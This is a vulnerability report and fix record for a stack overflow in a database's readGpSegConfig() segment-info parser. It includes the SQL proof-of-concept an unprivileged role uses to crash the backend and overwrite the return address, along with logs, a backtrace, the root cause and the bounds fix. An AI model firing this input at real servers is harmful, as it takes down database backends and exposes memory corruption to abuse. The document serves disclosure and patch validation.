# External FTS segment info parser stack overflow

Status: **confirmed SQL-reachable core SIGSEGV; bounds fix is being committed on `sql-segfault-search-next-30`.**

## Exposure and SQL reproduction

`gp_rewrite_segments_info(text)` is OID 7093 in `src/include/catalog/pg_proc.dat` and has default PUBLIC EXECUTE. Internal-FTS builds reject this function, but `--enable-external-fts` builds call `rewriteSegments()`, which parses the supplied text in `readGpSegConfig()`.

On an external-FTS build, an ordinary role can run:

```sql
SET ROLE segprobe;
SELECT pg_catalog.gp_rewrite_segments_info(
  '1 0 p p s u 40000 ' || repeat('H', 10000000) || ' 127.0.0.1 /tmp');
```

The role has no superuser requirement; `has_function_privilege('segprobe', 'pg_catalog.gp_rewrite_segments_info(text)', 'EXECUTE')` returned true.

## Root cause

`readGpSegConfig()` has fixed stack arrays for hostname, address, and datadir, but used unbounded `%s` conversions in `sscanf()`. The SQL-controlled hostname token overwrote the stack.

## Runtime evidence

The SQL was run on an external-FTS utility server. The backend terminated with signal 11. The build used the repository's `--enable-external-fts` option plus a temporary compile-only workaround for an unrelated `guc_gp.c` reference to an internal-FTS-only helper; no source in the worktree was changed for that workaround.

Client output:

```text
server closed the connection unexpectedly
	This probably means the server terminated abnormally
	before or while processing the request.
connection to server was lost
```

Postmaster log:

```text
server process (PID 4049736) was terminated by signal 11: Segmentation fault
Failed process was running: SET ROLE segprobe; SELECT pg_catalog.gp_rewrite_segments_info('1 0 p p s u 40000 ' || repeat('H', 10000000) || ' 127.0.0.1 /tmp');
```

Core backtrace:

```text
Program terminated with signal SIGSEGV, Segmentation fault.
#0  0x00007f0b1fd06a10 in ?? () from /lib/x86_64-linux-gnu/libgcc_s.so.1
#1  0x00007f0b1fd0891e in _Unwind_Backtrace () from /lib/x86_64-linux-gnu/libgcc_s.so.1
#2  0x00007f0b1fc080d3 in backtrace () from /lib/x86_64-linux-gnu/libc.so.6
#3  0x0000562b0fd7a370 in gp_backtrace (...) at elog.c:5421
#4  0x0000562b0fd7a645 in StandardHandlerForSigillSigsegvSigbus_OnMainThread (...) at elog.c:5558
#5  <signal handler called>
#6  0x00007f0b1fb420de in ?? () from /lib/x86_64-linux-gnu/libc.so.6
#7  0x00007f0b1fb31c2c in __isoc23_sscanf () from /lib/x86_64-linux-gnu/libc.so.6
#8  0x0000562b0fe46b2e in readGpSegConfig (...) at cdbutil.c:2402
#9  0x4848484848484848 in ?? ()
```

The first return address after `readGpSegConfig()` is overwritten with `0x4848484848484848` (`'H'` bytes).

## Fix and validation

`readGpSegConfig()` now bounds hostname, address, and datadir conversions to their stack-buffer capacities. It also checks the position after the final field, so a truncated oversized token or extra trailing data raises the existing decode error instead of being silently accepted. `make -C src/backend/cdb cdbutil.o` succeeds in the current build. After rebuilding and relinking the external-FTS backend, the same oversized SQL input returned the expected decode error and the backend remained usable:

```text
ERROR: cannot decode config info from ETCD. sscanf rc=10 (cdbutil.c:2412)
 ?column?
----------
       42
(1 row)
```

The post-fix probe used the same `gp_rewrite_segments_info()` call shown above with a 10,000,000-character hostname token. This confirms that the bounded parser rejects the truncated field without crashing.
